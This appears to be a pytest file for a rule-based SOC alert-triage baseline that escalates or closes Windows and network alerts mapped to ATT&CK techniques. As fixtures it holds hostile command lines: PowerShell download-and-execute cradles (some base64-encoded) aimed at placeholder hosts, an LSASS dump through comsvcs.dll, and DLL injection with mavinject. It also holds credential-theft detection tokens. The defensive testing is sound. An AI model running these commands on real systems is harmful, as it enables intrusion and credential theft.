"""B2 rule baseline (ADR-016, docs/baseline-b2.md): one positive and one negative case per rule."""
import os

import pytest

from agent.schemas.triage_schema import (
    FactFindingOutput, NetworkContext, NormalizedAlert, ProcessContext, ProcessInfo, RegistryContext, TriageDecision,
)
from agent.verdict.evaluator import VerdictAgent
from agent.verdict.rule_baseline import (
    PlaybookInventory, RuleBaselineB2, decoded_payloads, parse_schtasks, read_table_after,
)
from evaluation.pseudonymized_elastic import PseudonymizedElasticClient
from integrations.task_allowlist import TaskAllowlist, format_task_allowlist_evidence

PLAYBOOKS = os.path.join(os.path.dirname(__file__), "..", "playbooks")
B2 = RuleBaselineB2.from_playbooks(PLAYBOOKS)
TASKS = TaskAllowlist.from_playbook(os.path.join(PLAYBOOKS, "PB-T1053.005-scheduled-task.md"))


def facts(**structured):
    return FactFindingOutput(alert_id="a", summary_of_events="", user_context="", structured_findings=structured)


def sysmon(rule_id, image="C:\\Windows\\System32\\schtasks.exe", cmd=None, args=None, parent=None, **ctx):
    return NormalizedAlert(
        alert_id="a", rule_id=rule_id, telemetry_source="sysmon",
        process_context=ProcessContext(
            process=ProcessInfo(name=image.split("\\")[-1], executable=image, command_line=cmd, args=args or []),
            parent_process=ProcessInfo(name=parent) if parent else None, **ctx),
    )


def schtasks(*args, parent="powershell.exe"):
    return sysmon("T1053.005", args=["schtasks.exe", "/create", *args], cmd="schtasks.exe /create " + " ".join(args),
                  parent=parent)


def rules(verdict):
    return {r.split(":")[0] for r in verdict.risk_factors}


def task_facts(alert):
    """What deterministic Stage 1 hands B2 for a schtasks alert (ADR-017)."""
    t = parse_schtasks(alert)
    return facts(task_allowlist=TASKS.evaluate(t["tn"], t["tr"], t["sc"]))


def b2_task(*args):
    alert = schtasks(*args)
    return B2.evaluate(alert, task_facts(alert))


# ── playbook tables ────────────────────────────────────────────────────

def test_task_allowlist_is_read_from_the_playbook():
    rows = TASKS.rows
    assert [r["task name"] for r in rows] == ["NightlyBackup", "IT-LogonCleanup", "LogRotate", "PatchReboot", "InventoryAgent"]
    assert rows[4]["action"] == '"C:\\Program Files\\InventoryAgent\\invagent.exe"'
    assert rows[0]["schedule"] == "DAILY"


def test_missing_table_reads_as_empty():
    assert read_table_after("# x\n\nno table here\n", "### Red-team hosts") == []
    assert read_table_after("### Red-team hosts\ntext\n### Next\n| a |\n|---|\n| 1 |\n", "### Red-team hosts") == []


def test_constants_written_in_playbook_prose_appear_in_their_playbooks():
    read = lambda n: open(os.path.join(PLAYBOOKS, n), encoding="utf-8").read()  # noqa: E731
    lsass = read("PB-T1003.001-lsass-dump.md")
    for token in ("svchost.exe", "WmiPrvSE.exe", "MsMpEng.exe", "cimwin32", "fastprox", "framedynos", "comsvcs.dll",
                  "dbghelp.dll", "dbgcore.dll", "mimilib.dll", "procdump", "taskmgr", "sekurlsa"):
        assert token in lsass, token
    c2 = read("PB-T1071.001-c2-beaconing.md")
    for token in ("HttpBrowser/1.0", "Wget/1.9+cvs-stable", "<|>", "A Network Trojan was detected"):
        assert token in c2, token


# ── T1053.005 ──────────────────────────────────────────────────────────

def test_schtasks_switches_are_parsed_from_args_or_command_line():
    a = schtasks("/tn", "NightlyBackup", "/tr", "powershell.exe -File C:\\Scripts\\backup.ps1", "/sc", "DAILY")
    assert parse_schtasks(a) == {"tn": "NightlyBackup", "tr": "powershell.exe -File C:\\Scripts\\backup.ps1", "sc": "DAILY"}
    b = sysmon("T1053.005", cmd='schtasks /create /tn "Job_OnLogon" /sc onlogon /tr "cmd.exe /c calc.exe"')
    assert parse_schtasks(b) == {"tn": "Job_OnLogon", "tr": "cmd.exe /c calc.exe", "sc": "onlogon"}


@pytest.mark.parametrize("action", ['"C:\\Program Files\\InventoryAgent\\invagent.exe"',
                                    "C:\\Program Files\\InventoryAgent\\invagent.exe"])
def test_full_allowlist_match_closes(action):
    v = b2_task("/tn", "InventoryAgent", "/tr", action, "/sc", "ONSTART")
    assert v.decision == TriageDecision.CLOSE and rules(v) == {"S-C1"}


def test_allowlisted_name_with_another_action_escalates():
    v = b2_task("/tn", "NightlyBackup", "/tr", "powershell.exe -File C:\\Users\\Public\\b.ps1", "/sc", "DAILY")
    assert v.decision == TriageDecision.ESCALATE and {"S-TP1", "S-TP5"} <= rules(v)


def test_allowlisted_name_with_another_schedule_escalates():
    v = b2_task("/tn", "NightlyBackup", "/tr", "powershell.exe -File C:\\Scripts\\backup.ps1", "/sc", "ONLOGON")
    assert rules(v) == {"S-TP5"}


def test_encoded_or_download_action_escalates():
    for action in ("powershell -enc SQBFAFgAIAAoAE4AZQB3AA==", "powershell IEX([Convert]::FromBase64String($x))",
                   "powershell (New-Object Net.WebClient).DownloadString('http://x')"):
        v = b2_task("/tn", "Sync", "/tr", action, "/sc", "daily")
        assert "S-TP2" in rules(v), action


def test_impersonating_and_random_names_escalate():
    assert "S-TP3" in rules(b2_task("/tn", "MicrosoftEdgeUpdateCore", "/tr", "a.exe", "/sc", "daily"))
    assert "S-TP4" in rules(b2_task("/tn", "a3f9bc21", "/tr", "a.exe", "/sc", "daily"))
    assert "S-TP4" not in rules(b2_task("/tn", "Job_OnLogon", "/tr", "a.exe", "/sc", "daily"))


def test_unknown_task_without_tp_signal_escalates_by_default():
    v = b2_task("/tn", "spawn", "/tr", "C:\\windows\\system32\\cmd.exe", "/sc", "ONCE")
    assert v.decision == TriageDecision.ESCALATE and rules(v) == {"DEFAULT-ESCALATE"}


def test_task_without_stage1_allowlist_result_cannot_close():
    alert = schtasks("/tn", "NightlyBackup", "/tr", "powershell.exe -File C:\\Scripts\\backup.ps1", "/sc", "DAILY")
    assert B2.evaluate(alert, facts()).decision == TriageDecision.ESCALATE
    assert B2.evaluate(alert, task_facts(alert)).decision == TriageDecision.CLOSE


def test_task_allowlist_reports_each_condition_without_a_verdict():
    assert TASKS.evaluate("NightlyBackup", "powershell.exe -File C:\\Scripts\\backup.ps1", "daily") == {
        "task_parsed": True, "task_name": "NightlyBackup", "name_allowlisted": True, "allowlisted_schedule": "DAILY",
        "action_matches": True, "schedule_matches": True, "all_conditions_met": True}
    wrong = TASKS.evaluate("\\NightlyBackup", "cmd.exe /c x", "DAILY")
    assert (wrong["action_matches"], wrong["schedule_matches"], wrong["all_conditions_met"]) == (False, True, False)
    assert TASKS.evaluate("spawn", "cmd.exe", "ONCE")["name_allowlisted"] is False
    assert TASKS.evaluate(None, "cmd.exe", "ONCE") == {"task_parsed": False}
    line = format_task_allowlist_evidence(wrong)
    assert "Action matches the allowlisted action: no" in line and "All Step 6 conditions met: no" in line
    for word in ("malicious", "benign", "escalate", "close"):
        assert word not in line.lower()


def test_collector_reports_the_task_allowlist_check_for_schtasks_alerts_only():
    from agent.fact_finding.collector import FactFindingAgent
    stage1 = FactFindingAgent(task_allowlist=TASKS)
    alert = schtasks("/tn", "LogRotate", "/tr", 'powershell.exe -File "C:\\Program Files\\LogRotate\\rotate.ps1"',
                     "/sc", "DAILY")
    out = stage1.process(alert)
    assert out.structured_findings["task_allowlist"]["all_conditions_met"] is True
    assert any(e.startswith("Authorized-task check") and "All Step 6 conditions met: yes" in e
               for e in out.evidence_extracted)
    other = stage1.process(sysmon("T1059.001", image="C:\\Windows\\System32\\powershell.exe", cmd="powershell -c x"))
    assert "task_allowlist" not in other.structured_findings
    assert not any(e.startswith("Authorized-task check") for e in other.evidence_extracted)
    assert "task_allowlist" not in FactFindingAgent(task_allowlist=TASKS, enable_enrichment=False).process(alert).structured_findings


# ── T1046 ──────────────────────────────────────────────────────────────

def scan(port):
    return NormalizedAlert(alert_id="a", rule_id="T1046", telemetry_source="suricata",
                           network_context=NetworkContext(source_ip="10.255.0.1", destination_ip="10.255.0.2",
                                                          destination_port=port))


ALL_MET = {"source_allowlisted": True, "hostname_matches": True, "within_window": True,
           "destination_in_scope": True, "port_in_scope": True, "all_conditions_met": True}


def test_t1046_full_allowlist_match_closes_even_on_a_sensitive_port():  # D4
    assert B2.evaluate(scan(445), facts(scanner_allowlist=ALL_MET)).decision == TriageDecision.CLOSE


def test_t1046_unlisted_source_escalates():
    assert rules(B2.evaluate(scan(3306), facts(scanner_allowlist={"source_allowlisted": False}))) == {"N-TP1"}


def test_t1046_sensitive_port_outside_row_escalates():
    r = {**ALL_MET, "port_in_scope": False, "all_conditions_met": False}
    assert rules(B2.evaluate(scan(3389), facts(scanner_allowlist=r))) == {"N-TP2"}
    assert rules(B2.evaluate(scan(8080), facts(scanner_allowlist=r))) == {"DEFAULT-ESCALATE"}


@pytest.mark.parametrize("result", [None, {"error": "timeout"}, {**ALL_MET, "within_window": None, "all_conditions_met": None}])
def test_t1046_unverifiable_allowlist_never_closes(result):
    assert B2.evaluate(scan(3306), facts(scanner_allowlist=result)).decision == TriageDecision.ESCALATE


# ── T1003.001 ──────────────────────────────────────────────────────────

def lsass(image, trace, parent=None):
    return sysmon("T1003.001", image=image, target_process_name="C:\\Windows\\system32\\lsass.exe",
                  granted_access="0x1410", call_trace=trace, parent=parent)


WMI_TRACE = "C:\\Windows\\System32\\cimwin32.dll+1a2b3|C:\\Windows\\System32\\wbem\\fastprox.dll+45c8"


def test_lsass_allowlisted_wmi_read_closes():
    v = B2.evaluate(lsass("C:\\Windows\\System32\\svchost.exe", WMI_TRACE), facts())
    assert v.decision == TriageDecision.CLOSE


def test_lsass_dump_tool_escalates():
    v = B2.evaluate(lsass("C:\\Windows\\System32\\rundll32.exe", "C:\\Windows\\System32\\comsvcs.dll+1"), facts())
    assert {"L-TP1", "L-TP2", "L-TP3"} <= rules(v)


def test_lsass_allowlisted_source_with_bad_trace_or_shell_parent_escalates():
    assert "L-TP2" in rules(B2.evaluate(lsass("C:\\Windows\\System32\\svchost.exe",
                                              "C:\\Windows\\SYSTEM32\\ntdll.dll+9d4a4|C:\\Windows\\SYSTEM32\\ntdll.dll+d7"), facts()))
    v = B2.evaluate(lsass("C:\\Windows\\System32\\svchost.exe", WMI_TRACE), facts(parent_process={"name": "cmd.exe"}))
    assert rules(v) == {"L-TP4"}


def test_lsass_defender_in_programdata_is_not_a_user_writable_hit():
    image = "C:\\ProgramData\\Microsoft\\Windows Defender\\Platform\\4.18.2\\MsMpEng.exe"
    assert B2.evaluate(lsass(image, "C:\\Windows\\SYSTEM32\\KERNELBASE.dll+1"), facts()).decision == TriageDecision.CLOSE


# ── T1055.001 ──────────────────────────────────────────────────────────

APPV_CMD = 'mavinject.exe 2480 /INJECTRUNNING "C:\\Program Files\\Microsoft Office\\root\\Office16\\AppvIsvSubsystems64.dll"'


def test_mavinject_cannot_close_without_the_app_v_site_fact():
    v = B2.evaluate(sysmon("T1055.001", image="C:\\Windows\\System32\\mavinject.exe", cmd=APPV_CMD,
                           parent="AppVClient.exe"), facts())
    assert v.decision == TriageDecision.ESCALATE and rules(v) == {"DEFAULT-ESCALATE"}


def test_mavinject_closes_when_app_v_is_documented():
    b2 = RuleBaselineB2(PlaybookInventory({"site_facts_t1055": [{"fact": "Microsoft App-V in use", "value": "yes"}]}))
    v = b2.evaluate(sysmon("T1055.001", image="C:\\Windows\\System32\\mavinject.exe", cmd=APPV_CMD,
                           parent="AppVClient.exe"), facts())
    assert v.decision == TriageDecision.CLOSE


def test_mavinject_from_shell_with_temp_dll_escalates():
    v = B2.evaluate(sysmon("T1055.001", image="C:\\Windows\\System32\\mavinject.exe",
                           cmd="mavinject.exe 4512 /INJECTRUNNING C:\\Users\\v\\AppData\\Local\\Temp\\x.dll",
                           parent="powershell.exe"), facts())
    assert {"D-TP1", "D-TP2"} <= rules(v)


# ── T1059.001 ──────────────────────────────────────────────────────────

def test_encoded_payload_is_decoded_before_matching():
    import base64
    payload = "IEX (New-Object Net.WebClient).DownloadString('http://203.0.113.5/a')"
    enc = base64.b64encode(payload.encode("utf-16-le")).decode()
    assert decoded_payloads(f"powershell.exe -NoP -enc {enc}") == [payload]
    v = B2.evaluate(sysmon("T1059.001", image="C:\\Windows\\System32\\powershell.exe",
                           cmd=f"powershell.exe -enc {enc}", parent="explorer.exe"), facts())
    assert "P-TP1" in rules(v)


def test_office_parent_escalates_and_inventory_match_closes():
    import base64
    script = "Get-CimInstance Win32_ComputerSystem"
    enc = base64.b64encode(script.encode("utf-16-le")).decode()
    alert = sysmon("T1059.001", image="C:\\Windows\\System32\\powershell.exe", cmd=f"powershell.exe -enc {enc}",
                   parent="CcmExec.exe")
    assert B2.evaluate(alert, facts()).decision == TriageDecision.ESCALATE  # no inventories yet (D2)
    b2 = RuleBaselineB2(PlaybookInventory({"management_tools": [{"process": "CcmExec.exe"}],
                                           "known_good_scripts": [{"decoded command": script}]}))
    assert b2.evaluate(alert, facts()).decision == TriageDecision.CLOSE
    office = sysmon("T1059.001", image="C:\\Windows\\System32\\powershell.exe", cmd="powershell.exe -c x",
                    parent="WINWORD.EXE")
    assert "P-TP2" in rules(B2.evaluate(office, facts()))


# ── T1071.001 ──────────────────────────────────────────────────────────

def http(src, dst, ua=None, category=None):
    return NormalizedAlert(alert_id="a", rule_id="T1071.001", telemetry_source="suricata",
                           network_context=NetworkContext(source_ip=src, destination_ip=dst, destination_port=80,
                                                          user_agent=ua, suricata_category=category))


def test_malware_user_agent_or_trojan_category_escalates():
    assert "H-TP1" in rules(B2.evaluate(http("10.0.0.1", "10.0.0.2", ua="*<|>*"), facts()))
    assert "H-TP2" in rules(B2.evaluate(http("10.0.0.1", "10.0.0.2", category="A Network Trojan was detected"), facts()))


def test_internal_destination_alone_does_not_close():
    v = B2.evaluate(http("192.168.31.132", "192.168.75.11"), facts())
    assert v.decision == TriageDecision.ESCALATE and rules(v) == {"DEFAULT-ESCALATE"}


def test_red_team_host_with_authorized_agent_closes_through_the_pseudonym_proxy():
    inv = PlaybookInventory({"red_team_hosts": [{"source ip": "192.168.75.50"}],
                             "automation_user_agents": [{"user agent": "LabProbe/2.0"}]})
    proxy = PseudonymizedElasticClient(inv)
    proxy.set_identity({"ips": {"10.255.0.5": "192.168.75.50"}})
    b2 = RuleBaselineB2(inv, ip_lookup=proxy)
    assert b2.evaluate(http("10.255.0.5", "10.255.0.6", ua="LabProbe/2.0"), facts()).decision == TriageDecision.CLOSE
    # documentation range used for public pseudonyms is not internal
    assert b2.evaluate(http("10.255.0.5", "203.0.113.7", ua="LabProbe/2.0"), facts()).decision == TriageDecision.ESCALATE


# ── T1547.001 ──────────────────────────────────────────────────────────

def runkey(writer, data, name):
    return NormalizedAlert(alert_id="a", rule_id="T1547.001", telemetry_source="sysmon",
                           process_context=ProcessContext(process=ProcessInfo(name=writer.split("\\")[-1], executable=writer)),
                           registry_context=RegistryContext(path="HKCU\\...\\Run\\" + name, value_name=name, data=data))


def test_run_key_shell_writer_or_user_path_escalates():
    v = B2.evaluate(runkey("C:\\Windows\\system32\\reg.exe", "C:\\Users\\v\\AppData\\x.exe", "a3f9bc21"), facts())
    assert {"R-TP1", "R-TP2", "R-TP3"} <= rules(v)


def test_run_key_installer_program_files_known_product_closes():
    alert = runkey("C:\\Windows\\System32\\msiexec.exe", "C:\\Program Files\\Vendor\\agent.exe", "VendorAgent")
    assert B2.evaluate(alert, facts()).decision == TriageDecision.ESCALATE  # no product list yet (D2)
    b2 = RuleBaselineB2(PlaybookInventory({"known_products": [{"value name": "VendorAgent"}]}))
    assert b2.evaluate(alert, facts()).decision == TriageDecision.CLOSE


# ── properties of the baseline ─────────────────────────────────────────

def test_unknown_technique_escalates():
    assert rules(B2.evaluate(NormalizedAlert(alert_id="a", rule_id="T1999"), facts())) == {"X-DEFAULT"}


def test_verdict_ignores_severity_risk_score_and_alert_id():
    nightly = schtasks("/tn", "NightlyBackup", "/tr", "powershell.exe -File C:\\Scripts\\backup.ps1", "/sc", "DAILY")
    cases = [
        (nightly, task_facts(nightly)),
        (scan(445), facts(scanner_allowlist=ALL_MET)),
        (lsass("C:\\Windows\\System32\\rundll32.exe", "x"), facts()),
    ]
    for alert, f in cases:
        base = B2.evaluate(alert, f).decision
        for sev, risk, aid in (("low", 21, "BNG-1"), ("critical", 99, "ATK-1")):
            changed = alert.model_copy(update={"severity": sev, "risk_score": risk, "alert_id": aid})
            assert B2.evaluate(changed, f).decision == base


def test_verdict_agent_uses_b2_without_confidence_policy():
    agent = VerdictAgent(rule_baseline=B2, confidence_threshold_close=0.99)
    v = agent.process(scan(445), facts(scanner_allowlist=ALL_MET))
    assert v.decision == TriageDecision.CLOSE and v.verdict_source == "rule_b2" and v.confidence_score == 1.0


def test_structured_findings_never_reach_the_llm_prompt():
    prompts = []

    class FakeLLM:
        def generate(self, prompt, **_):
            prompts.append(prompt)
            return '{"decision": "ESCALATE", "confidence_score": 0.9, "reasoning": "r", "risk_factors": ["x"]}'

    agent = VerdictAgent(ollama_client=FakeLLM())
    alert = scan(445)
    agent.process(alert, facts())
    agent.process(alert, facts(scanner_allowlist=ALL_MET, parent_process={"name": "cmd.exe"}))
    assert prompts[0] == prompts[1]


def test_collector_keeps_the_evidence_note_and_adds_the_structured_result():
    from agent.fact_finding.collector import FactFindingAgent
    from integrations.scanner_allowlist import format_allowlist_evidence

    result = {**ALL_MET, "scanner": "Health-check script", "owner": "IT-Ops", "window_text": "24/7",
              "ports_text": "445, 3389", "alert_time_utc": "Tue 15:50", "destination_port": 445}

    class Allowlist:
        def evaluate(self, **_):
            return dict(result)

    out = FactFindingAgent(scanner_allowlist=Allowlist()).process(scan(445))
    assert out.structured_findings["scanner_allowlist"] == result
    assert format_allowlist_evidence(result) in out.evidence_extracted


def test_harness_builds_a_b2_orchestrator_without_llm():
    from evaluation.replay_harness import ABLATION_CONFIGS, ReplayHarness
    cfg = next(c for c in ABLATION_CONFIGS if c["config_id"] == "rule_baseline_b2")
    assert cfg["mode"] == "rule_b2" and cfg["enable_enrichment"] and cfg.get("optional")
    orch = ReplayHarness._init_orchestrator(mode="rule_b2", model_name="none", elastic_client=None)
    assert orch.verdict_agent.rule_baseline is not None and orch.verdict_agent.ollama_client is None
    assert orch.fact_finding_mode == "deterministic"
